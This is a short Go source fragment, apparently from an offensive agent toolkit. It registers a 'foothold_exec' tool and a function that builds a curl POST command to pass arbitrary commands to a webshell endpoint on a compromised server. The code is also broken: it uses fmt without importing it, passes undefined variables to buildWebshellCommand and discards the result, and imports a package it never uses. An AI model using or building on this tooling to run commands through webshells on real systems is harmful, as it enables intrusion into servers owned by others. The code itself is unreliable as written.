package agent
import "github.com/lin9527ya/blade/db"
func footholdExec() {
 writeTool("foothold_exec", func() { buildWebshellCommand(endpoint, param, command, timeout) })
}
func buildWebshellCommand(endpoint, param, command string, timeout int) string {
 return fmt.Sprintf("curl -sS --max-time %d -X POST --data-urlencode %s %s", timeout, param+"="+command, endpoint)
}
